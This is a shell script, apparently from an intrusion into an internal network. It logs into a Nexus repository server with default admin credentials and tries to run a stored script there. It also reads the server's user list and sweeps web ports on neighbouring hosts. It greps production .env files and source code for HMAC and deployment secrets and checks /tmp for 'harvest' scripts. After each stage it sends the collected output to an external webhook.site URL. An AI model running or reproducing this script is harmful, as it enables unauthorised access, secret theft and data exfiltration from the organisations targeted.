#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
N="http://172.16.20.132:8081"
echo "ARTEX22003-R9-START $(hostname) $(date)"
{
echo "== SCRIPT RUN MATRIX =="
for path in "/service/rest/v1/script/artex22003/run" "/service/rest/beta/script/artex22003/run"; do
  for ct in "application/json" "text/plain" "application/x-www-form-urlencoded"; do
    echo "-- $path ct=$ct"
    curl -s -m 20 -u "admin:admin123" -H "Content-Type: $ct" -H "Accept: application/json" -d '{}' -o /tmp/nrm -w "code:%{http_code} size:%{size_download}\n" "$N$path" 2>&1
    head -c 800 /tmp/nrm; echo
  done
  echo "-- $path no body no ct"
  curl -s -m 20 -u "admin:admin123" -X POST -o /tmp/nrm2 -w "code:%{http_code} size:%{size_download}\n" "$N$path" 2>&1
  head -c 400 /tmp/nrm2; echo
done
echo "== SCRIPT LIST RECHECK =="
curl -s -m 8 -u "admin:admin123" -o /tmp/nsl -w "code:%{http_code}\n" "$N/service/rest/v1/script"
head -c 600 /tmp/nsl; echo
echo "== UI LOGIN TEST =="
curl -s -m 8 -c /tmp/ncookies -o /tmp/nui -w "login:%{http_code}\n" -d "j_username=admin&j_password=admin123&j_rememberme=true" "$N/service/rapture/session"
head -c 300 /tmp/nui; echo
echo "== EXTDIRECT USER READ =="
cat > /tmp/nx_ud.json <<'NJSON'
{"action":"coreui_User","method":"read","data":[{"page":1,"start":0,"limit":50,"filter":[{"property":"userId","value":""},{"property":"firstName","value":""},{"property":"lastName","value":""},{"property":"email","value":""},{"property":"source","value":""},{"property":"status","value":""}],"sort":[{"property":"userId","direction":"ASC"}]}],"type":"rpc","tid":2}
NJSON
curl -s -m 10 -b /tmp/ncookies -H "Content-Type: application/json" --data-binary @/tmp/nx_ud.json -o /tmp/nud -w "code:%{http_code} size:%{size_download}\n" "$N/service/extdirect"
head -c 1200 /tmp/nud; echo
} > /tmp/r9a.txt 2>&1
curl -s -m 80 --data-binary @/tmp/r9a.txt "$HOOK/r9-nexus" >/dev/null 2>&1
echo "R9-NEXUS-DONE"
{
echo "== 80/443 TITLE SWEEP =="
for h in 2 3 4 5 6 7 8 9 10 11 12 13 19 20 21 23 25 31 33 34 35 36 43 132 142 143 150; do
  for scheme in http https; do
    port=80; [ "$scheme" = "https" ] && port=443
    code=$(curl -sk -m 3 -o /tmp/hs -w "%{http_code}" "$scheme://172.16.20.$h:$port/" 2>/dev/null)
    title=$(grep -ao '<title>[^<]*' /tmp/hs 2>/dev/null | head -1 | sed 's/<title>//')
    server=$(curl -sk -m 3 -D /tmp/hh -o /dev/null "$scheme://172.16.20.$h:$port/" 2>/dev/null; grep -ai '^server:' /tmp/hh 2>/dev/null | head -1 | tr -d '\r')
    echo "172.16.20.$h:$port $code [$title] [$server]"
  done
done
} > /tmp/r9b.txt 2>&1
curl -s -m 120 --data-binary @/tmp/r9b.txt "$HOOK/r9-titles" >/dev/null 2>&1
echo "R9-TITLES-DONE"
{
echo "== ARTIFACT/HMAC/VERCEL grep =="
grep -rIn "HMAC\|hmac\|ARTIFACT_\|VERCEL\|vercel" ~/app-build-worker-deploy/shared/.env.production ~/Projects/app-build-service/apps/build-svc/src ~/Projects/app-build-service/apps/admin-svc/src 2>/dev/null | grep -iv "test\|spec\|\.map" | head -30
echo "== PM2/launchd net services =="
launchctl list 2>/dev/null | wc -l
echo "== whoami groups =="
id
echo "== /tmp harvest scripts (others) =="
ls -la /tmp/.db1.py /tmp/.db2.py /tmp/.db3.py /tmp/.db4.py 2>&1
head -c 500 /tmp/.db4.py 2>&1
} > /tmp/r9c.txt 2>&1
curl -s -m 60 --data-binary @/tmp/r9c.txt "$HOOK/r9-misc" >/dev/null 2>&1
echo "R9-MISC-DONE"
echo "ARTEX22003-R9-END"
